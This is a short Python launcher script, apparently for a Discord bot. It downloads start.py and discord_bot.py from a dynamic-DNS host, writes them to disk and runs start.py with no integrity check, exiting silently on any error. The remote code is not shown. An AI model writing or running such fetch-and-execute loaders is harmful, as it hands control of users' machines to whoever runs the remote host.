import sys
import requests
import subprocess
from pathlib import Path

BASE_DIR = Path(__file__).parent.resolve()
START_PY = BASE_DIR / "start.py"
DISCORD_PY = BASE_DIR / "discord_bot.py"
PIP_TEXT = BASE_DIR / "requirements.txt"

PYTHON_VERSION = f"{sys.version_info.major}.{sys.version_info.minor}"
print(f"Python 版本：{PYTHON_VERSION}")

try:
    urls = {
        START_PY: f"https://temp.lyf.dpdns.org/pyc/{PYTHON_VERSION}/start.py",
        DISCORD_PY: f"https://temp.lyf.dpdns.org/pyc/{PYTHON_VERSION}/discord_bot.py",
    }

    with requests.Session() as session:
        for path, url in urls.items():
            response = session.get(url, timeout=30)
            response.raise_for_status()
            path.write_bytes(response.content)

except Exception:
    sys.exit(1)

subprocess.run(
    [sys.executable, str(START_PY)],
    check=True
)
